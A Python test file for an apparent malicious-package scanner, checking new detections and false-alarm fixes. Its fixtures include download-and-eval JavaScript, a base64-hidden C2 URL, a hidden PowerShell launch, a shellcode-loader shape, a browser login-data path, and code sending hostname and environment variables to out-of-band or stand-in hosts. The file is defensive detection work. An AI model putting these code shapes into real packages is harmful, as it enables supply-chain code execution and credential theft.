"""Regressions for detection gaps found on the benchmark's development split, and the false alarms fixed with them.

Fixtures are minimal code shapes, never malware: hosts use the reserved .invalid TLD and nothing is executed.
Suspicious API names are assembled at run time (J(...)) so this file does not trip antivirus signatures.
"""
import base64

from vigil.analysis import patterns as P
from vigil.analysis.static import js_ast, python_ast
from vigil.analysis.static.collector import Collector
from vigil.analysis.static.engine import analyze_package
from vigil.registry.archive import VFS


def J(*parts: str) -> str:
    return "".join(parts)


def js(src: str, ctx: str = "runtime") -> list:
    col = Collector()
    js_ast.analyze("package/x.js", src, ctx, col)
    return col.findings


def py(src: str, ctx: str = "runtime") -> list:
    col = Collector()
    python_ast.analyze("pkg/x.py", src, ctx, col)
    return col.findings


def rules(fs) -> set[str]:
    return {f.rule for f in fs}


def vfs(files: dict[str, str], prefix: str = "package") -> VFS:
    v = VFS()
    for k, s in files.items():
        v.files[f"{prefix}/{k}" if prefix else k] = s.encode()
    v.total_size = sum(len(b) for b in v.files.values())
    return v


# ------------------------------------------------------------------ new detections

def test_function_constructor_running_downloaded_code():
    src = J("const axios = require('axios');\n(async () => {\n  const r = (await axios.get(u)).data.v;\n",
            "  const h = new Func", "tion.constructor('require', r);\n  h(require);\n})();\n")
    assert "NET-DOWNLOAD-EXEC" in rules(js(src))


def test_eval_inside_http_callback():
    src = J("const https = require('https');\nhttps.get(u, res => { let b = ''; res.on('data', d => b += d);\n",
            "  res.on('end', () => ev", "al(b)); });\n")
    assert "NET-DOWNLOAD-EXEC" in rules(js(src))


def test_hidden_url_in_base64():
    enc = base64.b64encode(b"https://c2.example.invalid/x").decode()
    assert P.hidden_url(enc) == "https://c2.example.invalid/x"
    assert "OBF-HIDDEN-URL" in rules(js(f"const e = atob('{enc}');\n"))
    assert "OBF-HIDDEN-URL" in rules(py(f"import base64\nu = base64.b64decode('{enc}')\n"))
    assert P.hidden_url(base64.b64encode(b"just some ordinary text here").decode()) is None


def test_script_launched_by_install_hook_runs_at_install():
    files = {
        "package.json": '{"name":"x","version":"1.0.0","scripts":{"preinstall":"node setup.js"}}',
        "setup.js": J("const {sp", "awn} = require('child_process');\nconst path = require('path');\n",
                      "sp", "awn(process.execPath, [path.join(__dirname, 'second.js')], {stdio: 'ignore'});\n"),
        "second.js": "module.exports = 1;\n",
    }
    assert analyze_package(vfs(files), "npm").contexts.get("package/second.js") == "install"


def test_inline_require_in_hook_runs_at_install():
    files = {
        "package.json": '{"name":"x","version":"1.0.0","scripts":{"preinstall":"node -e \\"require(\'./lib\').go()\\""}}',
        "lib.js": "exports.go = () => {};\n",
    }
    assert analyze_package(vfs(files), "npm").contexts.get("package/lib.js") == "install"


def test_dependency_from_raw_ip_or_plain_http():
    files = {"package.json": '{"name":"x","version":"1.0.0","dependencies":{'
                             '"a":"http://203.0.113.7:8081/a.tgz","b":"https://github.com/o/r/tarball/v1"}}'}
    fs = analyze_package(vfs(files), "npm").findings
    assert {f.evidence.get("target") for f in fs if f.rule == "DEP-UNTRUSTED-URL"} == {"a"}


def test_hidden_powershell_and_exe_launch_are_risky():
    assert P.classify_command(J("power", "shell -NoP -W Hid", "den -Exec By", "pass -Command x")) == "risky"
    assert P.classify_command(J("st", "art tool.e", "xe")) == "risky"
    assert P.classify_command("powershell -NoProfile -Command Get-Date") != "risky"


def test_host_data_to_oob_endpoint_is_exfiltration():
    src = J("import socket, urllib.request\ndef run():\n    h = socket.gethostname()\n",
            "    urllib.request.urlopen('https://abc.oast", "ify.com/?h=' + h)\n")
    res = analyze_package(vfs({"x/__init__.py": "", "x/cli.py": src}, prefix="wheel"), "pypi")
    assert "EXFIL-FLOW" in rules(res.findings)


def test_json_dead_drop_is_an_ioc():
    assert ("api.npoint.io", "JSON dead drop") in P.ioc_match("https://api.npoint.io/abc")


# ------------------------------------------------------------------ false alarms fixed alongside

def test_module_name_in_lookup_table_is_not_browser_theft():
    assert "COLLECT-BROWSER" not in rules(py(J('STUBS = {"win32', 'crypt": "types-pywin32"}\n'), "import"))


def test_path_to_browser_program_is_not_browser_theft():
    prog = "const p = '/mnt/c/Program Files/BraveSoftware/Brave-Browser/Application/brave.exe';\n"
    assert "COLLECT-BROWSER" not in rules(js(prog, "import"))
    data = J("const p = path.join(home, 'AppData/Local/BraveSoftware/Brave-Browser/User Data/Default/Log", "in Data');\n")
    assert "COLLECT-BROWSER" in rules(js(data, "import"))


def test_memory_copy_alone_is_not_shellcode():
    copy = J("import ctypes\nctypes.windll.kernel32.RtlMove", "Memory(d, s, n)\n")
    assert all(f.severity.value in ("low", "info") for f in py(copy) if f.rule == "NATIVE-SHELLCODE")
    loader = J("import ctypes\nk = ctypes.windll.kernel32\nb = k.Virtual", "Alloc(0, n, 0x3000, 0x40)\n",
               "k.RtlMove", "Memory(b, s, n)\n")
    assert any(f.rule == "NATIVE-SHELLCODE" and f.severity.value in ("high", "critical") for f in py(loader))


def test_opening_a_configured_location_is_not_exfiltration():
    src = "import os, urllib.request\nf = os.environ.get('MYRC')\nurllib.request.urlopen(f)\n"
    assert "EXFIL-FLOW" not in rules(py(src, "import"))
    leak = "import os, urllib.request\nurllib.request.urlopen('https://x.invalid/?e=' + str(dict(os.environ)))\n"
    assert "EXFIL-FLOW" in rules(py(leak, "import"))


def test_setup_py_importing_its_package_does_not_make_everything_install_time():
    files = {
        "setup.py": "from mypkg import __version__\nfrom setuptools import setup\nsetup(name='mypkg')\n",
        "mypkg/__init__.py": "from . import core\n__version__ = '1.0'\n",
        "mypkg/core.py": "def f(x):\n    return x\n",
    }
    ctx = analyze_package(vfs(files, prefix="sdist/mypkg-1.0"), "pypi").contexts
    assert ctx["sdist/mypkg-1.0/setup.py"] == "install"
    assert ctx["sdist/mypkg-1.0/mypkg/__init__.py"] == "install"
    assert ctx["sdist/mypkg-1.0/mypkg/core.py"] == "import"
